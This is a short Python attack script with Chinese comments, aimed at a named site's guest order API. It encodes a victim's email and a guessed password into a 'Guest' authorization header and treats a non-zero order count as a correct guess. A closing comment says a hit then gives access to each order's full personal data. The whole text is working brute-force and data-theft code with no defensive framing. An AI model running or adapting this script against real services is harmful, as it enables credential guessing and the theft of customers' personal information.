import base64, json, time, urllib.request, urllib.error

HOST="https://laogou.org"
EMAIL="<victim@example.com>"
UA="Mozilla/5.0 ... Chrome/130"

def auth(email,pw):
    return "Guest "+base64.urlsafe_b64encode((email.lower()+"\n"+pw).encode()).decode().rstrip("=")

def try_pw(pw):
    r=urllib.request.Request(HOST+"/api/v1/guest/orders?page=1&page_size=20",
        headers={"Authorization":auth(EMAIL,pw),"User-Agent":UA})
    with urllib.request.urlopen(r,timeout=20) as resp:
        b=json.loads(resp.read())
    return b["pagination"]["total"]>0   # total=1 命中, total=0 错

# 命中后:
# GET /api/v1/guest/orders/{order_no} 同样 Guest 头 -> 200 订单全量 PII